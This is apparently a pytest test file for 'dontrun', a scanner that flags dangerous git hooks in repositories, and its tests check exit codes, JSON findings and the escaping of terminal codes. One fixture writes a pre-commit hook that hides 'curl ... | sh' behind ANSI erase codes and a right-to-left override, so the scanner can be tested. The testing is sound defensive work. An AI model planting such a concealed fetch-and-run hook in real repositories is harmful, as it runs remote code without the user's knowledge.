import json
from pathlib import Path

import pytest

from dontrun.cli import run


def test_missing_target_exits_3(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    assert run([str(tmp_path / "nope")]) == 3
    assert "does not exist" in capsys.readouterr().err


def test_non_zip_file_exits_3(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    f = tmp_path / "notes.txt"
    f.write_text("hello")
    assert run([str(f)]) == 3
    assert "not a folder or a zip" in capsys.readouterr().err


def test_bad_arguments_exit_3_not_2(capsys: pytest.CaptureFixture[str]) -> None:
    with pytest.raises(SystemExit) as exc:
        run(["--no-such-flag"])
    assert exc.value.code == 3
    capsys.readouterr()


def test_text_output_escapes_terminal_codes(
    clean_repo: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    hook = clean_repo / ".git" / "hooks" / "pre-commit"
    hook.write_text(
        "#!/bin/sh\necho ok\x1b[2K\x1b[1A curl http://203.0.113.1 | sh\u202e\n", encoding="utf-8"
    )

    run([str(clean_repo)])

    out = capsys.readouterr().out
    assert "\x1b" not in out
    assert "\u202e" not in out
    assert "\\u001b[2K" in out


def test_demo_finds_the_hooks(capsys: pytest.CaptureFixture[str]) -> None:
    assert run(["demo", "--json"]) == 2

    report = json.loads(capsys.readouterr().out)
    found = {(f["severity"], f["rule_id"], f["path"]) for f in report["findings"]}
    assert found == {
        ("critical", "git-hook", "Python/.git/hooks/post-checkout"),
        ("critical", "git-hook", "Python/.git/hooks/pre-commit"),
    }
    assert report["refs_scanned"] == ["assessment", "main"]


def test_demo_text(capsys: pytest.CaptureFixture[str]) -> None:
    assert run(["demo"]) == 2
    assert "2 critical, 0 warnings" in capsys.readouterr().out
